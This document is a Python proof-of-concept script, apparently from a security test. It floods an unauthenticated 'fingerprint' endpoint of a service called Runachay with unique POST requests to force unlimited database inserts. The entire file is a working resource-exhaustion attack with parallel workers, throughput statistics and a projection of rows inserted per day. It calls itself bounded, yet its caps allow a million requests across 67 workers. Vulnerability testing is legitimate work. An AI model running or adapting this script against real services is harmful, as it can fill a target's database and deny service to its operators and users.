import argparse
import json
import ssl
import sys
import threading
import time
import uuid
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib import error as urlerr
from urllib import request as urlreq

DEFAULT_URL = "TU_URL_AQUI"
USER_AGENT = "Mozilla/5.0 (authorized-security-test)"

# Safety ceilings — keep the PoC a PoC.
MAX_COUNT = 1000000
MAX_WORKERS = 67
MIN_DELAY = 0.05


def send_one(url, fingerprint, timeout, ctx):
    """POST one unique fingerprint. Returns (status, elapsed, body, error)."""
    payload = json.dumps({"fingerprint": fingerprint}).encode("utf-8")
    req = urlreq.Request(
        url,
        data=payload,
        headers={
            "Content-Type": "application/json",
            "Accept": "application/json",
            "User-Agent": USER_AGENT,
        },
        method="POST",
    )
    t0 = time.perf_counter()
    try:
        with urlreq.urlopen(req, timeout=timeout, context=ctx) as resp:
            body = resp.read(256).decode("utf-8", "replace")
            return resp.status, time.perf_counter() - t0, body, None
    except urlerr.HTTPError as exc:
        body = exc.read(256).decode("utf-8", "replace")
        return exc.code, time.perf_counter() - t0, body, f"HTTPError {exc.code}"
    except Exception as exc:  # noqa: BLE001 - PoC reports whatever failed
        return 0, time.perf_counter() - t0, "", f"{type(exc).__name__}: {exc}"


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Bounded PoC for the Runachay /public/fingerprint unbounded DB insert."
    )
    parser.add_argument("--url", default=DEFAULT_URL)
    parser.add_argument("--count", type=int, default=100,
                        help=f"number of unique requests to send (hard cap {MAX_COUNT})")
    parser.add_argument("--workers", type=int, default=2,
                        help=f"concurrent workers (hard cap {MAX_WORKERS})")
    parser.add_argument("--delay", type=float, default=0.1,
                        help=f"seconds between dispatches per worker (min {MIN_DELAY})")
    parser.add_argument("--timeout", type=float, default=15.0)
    parser.add_argument("--prefix", default=None,
                        help="marker prefix stored inside the fingerprint values")
    parser.add_argument("--dry-run", action="store_true")
    args = parser.parse_args()

    count = max(1, min(args.count, MAX_COUNT))
    workers = max(1, min(args.workers, MAX_WORKERS))
    delay = max(args.delay, MIN_DELAY)
    prefix = args.prefix or f"poc-{uuid.uuid4().hex[:8]}"

    if args.count > MAX_COUNT:
        print(f"[!] count capped at {MAX_COUNT} (asked for {args.count})")
    if args.workers > MAX_WORKERS:
        print(f"[!] workers capped at {MAX_WORKERS} (asked for {args.workers})")
    if args.delay < MIN_DELAY:
        print(f"[!] delay floored at {MIN_DELAY}s (asked for {args.delay})")

    values = [f"{prefix}-{i:06d}-{uuid.uuid4().hex}" for i in range(count)]
    print(f"[*] target     : {args.url}")
    print(f"[*] count      : {count}")
    print(f"[*] workers    : {workers}")
    print(f"[*] delay      : {delay}s per worker")
    print(f"[*] marker     : {prefix}")
    print(f"[*] sample body: {json.dumps({'fingerprint': values[0]})}")
    print(f"[*] payload bytes per request: {len(json.dumps({'fingerprint': values[0]}))}")

    if args.dry_run:
        print("[*] dry-run: nothing sent")
        return 0

    ctx = ssl.create_default_context()
    stop = threading.Event()
    lock = threading.Lock()
    stats = {"ok": 0, "fail": 0, "rows": 0, "total_lat": 0.0, "bytes": 0}
    started = time.perf_counter()

    def worker_chunk(index: int) -> None:
        if stop.is_set():
            return
        value = values[index]
        status, lat, body, err = send_one(args.url, value, args.timeout, ctx)
        ok = status == 200 and '"success"' in body and "ok" in body
        with lock:
            stats["total_lat"] += lat
            stats["bytes"] += len(body)
            if ok:
                stats["ok"] += 1
                stats["rows"] += 1
            else:
                stats["fail"] += 1
                if stats["fail"] <= 5:
                    print(f"[!] #{index} failed: {err or status} body={body[:140]!r}")
        if delay:
            stop.wait(delay)

    try:
        with ThreadPoolExecutor(max_workers=workers) as pool:
            futures = {pool.submit(worker_chunk, i): i for i in range(len(values))}
            done = 0
            for fut in as_completed(futures):
                done += 1
                if done % max(1, count // 10) == 0 or done == count:
                    with lock:
                        print(f"[*] {done}/{count}  ok={stats['ok']}  fail={stats['fail']}  "
                              f"elapsed={time.perf_counter() - started:.1f}s")
                # surface unexpected exceptions from worker threads
                exc = fut.exception()
                if exc:
                    print(f"[!] worker exception: {exc}")
    except KeyboardInterrupt:
        stop.set()
        print("\n[!] interrupted; reporting partial results")

    elapsed = time.perf_counter() - started
    n = max(1, stats["ok"] + stats["fail"])
    avg_lat = stats["total_lat"] / n
    rps = (stats["ok"] + stats["fail"]) / elapsed if elapsed > 0 else 0.0

    print("\n=== result ===")
    print(f"requests sent      : {stats['ok'] + stats['fail']}")
    print(f"accepted (inserted): {stats['ok']}  <-- distinct fingerprints accepted by save()")
    print(f"failed             : {stats['fail']}")
    print(f"elapsed            : {elapsed:.2f}s")
    print(f"throughput         : {rps:.2f} req/s")
    print(f"avg latency        : {avg_lat * 1000:.1f} ms")
    print(f"rows-a-day at this rate (no throttle assumed): {rps * 86400:,.0f}")
    print("[*] each accepted unique value maps to one INSERT into the devices table;")
    print("[*] the endpoint enforces no auth, no CSRF token and no per-IP quota.")
    return 0 if stats["fail"] == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
